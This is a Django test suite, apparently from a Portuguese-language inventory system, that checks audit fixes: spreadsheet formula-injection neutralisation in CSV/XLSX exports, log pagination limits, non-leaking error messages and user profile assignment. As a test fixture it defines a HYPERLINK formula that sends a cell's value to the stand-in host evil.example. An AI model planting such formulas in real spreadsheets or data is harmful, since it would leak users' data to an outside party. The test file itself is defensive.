"""Correções rápidas da auditoria: injeção de fórmula, paginação dos logs, vazamento de erros e perfis."""
import csv
import io
import json
import uuid
from datetime import date
from decimal import Decimal
from unittest.mock import patch

import openpyxl
from django.contrib.auth.models import Group, User
from django.test import Client, RequestFactory, TestCase
from django.urls import reverse

from notifications.models import NotificationLog

from .models import FechamentoMensal, ItemFechamento, Produto
from .views import exportar_atual_xlsx, exportar_csv
from .views.helpers import neutralizar_formulas, texto_seguro_csv

FORMULA = '=HYPERLINK("http://evil.example/?x="&A1,"clique")'


class InjecaoDeFormulaTests(TestCase):
    def setUp(self):
        self.client = Client()
        self.user = User.objects.create_superuser('dono', password='x')
        self.client.force_login(self.user)

    def requisicao(self):
        req = RequestFactory().get('/')
        req.user = self.user
        return req

    def test_texto_seguro_csv_prefixa_apenas_texto_perigoso(self):
        for perigoso in ('=1+1', '+cmd', '-cmd', '@SUM(A1)', '\tx', '\rx'):
            with self.subTest(valor=perigoso):
                self.assertEqual(texto_seguro_csv(perigoso), "'" + perigoso)
        self.assertEqual(texto_seguro_csv('Papel A4'), 'Papel A4')
        self.assertEqual(texto_seguro_csv(''), '')
        self.assertEqual(texto_seguro_csv(Decimal('-3')), Decimal('-3'))  # número não é alterado
        self.assertIsNone(texto_seguro_csv(None))

    def test_neutralizar_formulas_so_toca_as_colunas_pedidas(self):
        ws = openpyxl.Workbook().active
        ws.append(['=A2', '=SUM(1,2)'])
        neutralizar_formulas(ws, [1])
        self.assertEqual(ws['A1'].data_type, 's')
        self.assertEqual(ws['B1'].data_type, 'f')

    def test_csv_de_produtos_nao_executa_formula(self):
        Produto.objects.create(descricao=FORMULA, tipo_produto='PAPEL', quantidade_base=Decimal('1'))
        # Rota legada sem URL ativa: chama a view direto.
        r = exportar_csv(self.requisicao())
        self.assertEqual(r.status_code, 200)
        linhas = list(csv.reader(io.StringIO(r.content.decode('utf-8'))))
        self.assertEqual(linhas[1][0], "'" + FORMULA)

    def test_xlsx_de_produtos_nao_executa_formula(self):
        Produto.objects.create(descricao=FORMULA, tipo_produto='PAPEL', quantidade_base=Decimal('1'))
        r = exportar_atual_xlsx(self.requisicao())
        self.assertEqual(r.status_code, 200)
        ws = openpyxl.load_workbook(io.BytesIO(r.content)).active
        celula = ws['B2']
        self.assertEqual(celula.data_type, 's')
        self.assertEqual(celula.value, FORMULA)  # o texto aparece intacto, sem virar fórmula

    def test_xlsx_do_fechamento_so_tem_formulas_nossas(self):
        fechamento = FechamentoMensal.objects.create(
            data_inicio=date(2026, 1, 1), data_fim=date(2026, 1, 31), usuario=self.user
        )
        ItemFechamento.objects.create(
            fechamento=fechamento, descricao=FORMULA, categoria_nome='=1+1', fornecedor_nome='@SUM(A1)',
            tipo_produto='PAPEL', unidade_medida='M', quantidade=Decimal('2'),
            preco_custo=Decimal('3'), preco_venda=Decimal('5'),
        )
        r = self.client.get(reverse('api_v1:fechamentos_exportar', kwargs={'id': fechamento.id}))
        self.assertEqual(r.status_code, 200)
        ws = openpyxl.load_workbook(io.BytesIO(r.content)).active
        linha = next(row for row in ws.iter_rows(min_row=5) if row[0].value == FORMULA)
        self.assertEqual(linha[0].data_type, 's')
        self.assertEqual(linha[2].data_type, 's')
        self.assertEqual(linha[2].value, '=1+1')
        # As fórmulas de total continuam sendo fórmulas de verdade.
        self.assertEqual(linha[8].data_type, 'f')
        self.assertEqual(linha[9].data_type, 'f')
        total = ws.cell(row=ws.max_row, column=9)
        self.assertEqual(total.data_type, 'f')


class LogsDeNotificacaoPaginacaoTests(TestCase):
    def setUp(self):
        self.client = Client()
        self.client.force_login(User.objects.create_superuser('super', password='x'))
        self.url = reverse('api_v1:notificacoes_logs')
        for i in range(130):
            NotificationLog.objects.create(
                event='stock.low', event_id=uuid.uuid4(), audience='compras', severity='warning', sucesso=True,
                payload={'i': i},
            )

    def pagina(self, **params):
        r = self.client.get(self.url, params)
        self.assertEqual(r.status_code, 200, r.content)
        return r.json()

    def test_page_size_zero_nao_gera_erro_500(self):
        corpo = self.pagina(page_size=0)
        self.assertEqual(len(corpo['itens']), 1)

    def test_page_size_negativo_e_limitado(self):
        self.assertEqual(len(self.pagina(page_size=-5)['itens']), 1)

    def test_page_size_enorme_tem_teto(self):
        self.assertEqual(len(self.pagina(page_size=100000)['itens']), 100)

    def test_valores_nao_numericos_voltam_ao_padrao(self):
        self.assertEqual(len(self.pagina(page_size='abc')['itens']), 20)

    def test_page_zero_ou_negativa_vira_primeira(self):
        self.assertEqual(self.pagina(page=0)['itens'][0]['id'], self.pagina(page=1)['itens'][0]['id'])
        self.assertEqual(self.pagina(page=-3)['itens'][0]['id'], self.pagina(page=1)['itens'][0]['id'])


class ErrosSemVazamentoTests(TestCase):
    def setUp(self):
        self.client = Client()
        self.client.force_login(User.objects.create_superuser('super', password='x'))

    def post_json(self, url, corpo):
        return self.client.post(url, json.dumps(corpo), content_type='application/json')

    def test_campo_faltando_nao_expoe_nome_interno(self):
        r = self.post_json(reverse('api_v1:notificacoes_destinatarios'), {'nome': 'So nome'})
        self.assertEqual(r.status_code, 400)
        erro = r.json()['erro']
        self.assertNotIn('telefone', erro)
        self.assertNotIn('KeyError', erro)

    def test_json_invalido_devolve_mensagem_generica(self):
        r = self.client.post(
            reverse('api_v1:notificacoes_destinatarios'), '{nao-e-json', content_type='application/json'
        )
        self.assertEqual(r.status_code, 400)
        self.assertNotIn('Expecting', r.json()['erro'])

    def test_erro_de_banco_nao_vaza_texto_interno(self):
        segredo = 'UNIQUE constraint failed: notifications_x.coluna_secreta'
        with patch('estoque.api.notificacoes.NotificationRecipient.objects.create', side_effect=Exception(segredo)):
            with self.assertLogs('estoque.api.notificacoes', level='ERROR'):
                r = self.post_json(
                    reverse('api_v1:notificacoes_destinatarios'),
                    {'nome': 'A', 'telefone': '5511999990000', 'audience_key': 'k'},
                )
        self.assertEqual(r.status_code, 400)
        self.assertNotIn('coluna_secreta', json.dumps(r.json()))

    def test_omie_erro_inesperado_nao_vaza_excecao(self):
        segredo = 'Traceback com /var/lib/segredo/caminho'
        with patch('estoque.api.omie.OmieClient', side_effect=RuntimeError(segredo)):
            with self.assertLogs('estoque.api.omie', level='ERROR'):
                r = self.client.get(reverse('api_v1:omie_notas'), {'forcar': 'true'})
        self.assertEqual(r.status_code, 500)
        self.assertNotIn('segredo', r.content.decode())


class CriarUsuarioPerfilTests(TestCase):
    def setUp(self):
        self.client = Client()
        self.client.force_login(User.objects.create_superuser('super', password='x'))
        self.gestor, _ = Group.objects.get_or_create(name='Gestor')

    def criar(self, **extra):
        corpo = {'username': 'novo', 'password': 'Senh@MuitoForte2026', **extra}
        return self.client.post(
            reverse('api_v1:usuarios_criar'), json.dumps(corpo), content_type='application/json'
        )

    def test_usuario_com_perfil_escolhido_nao_acumula_visualizador(self):
        r = self.criar(grupo_id=self.gestor.id)
        self.assertEqual(r.status_code, 200, r.content)
        grupos = list(User.objects.get(username='novo').groups.values_list('name', flat=True))
        self.assertEqual(grupos, ['Gestor'])

    def test_sem_perfil_escolhido_fica_como_visualizador(self):
        self.assertEqual(self.criar().status_code, 200)
        grupos = list(User.objects.get(username='novo').groups.values_list('name', flat=True))
        self.assertEqual(grupos, ['Visualizador'])
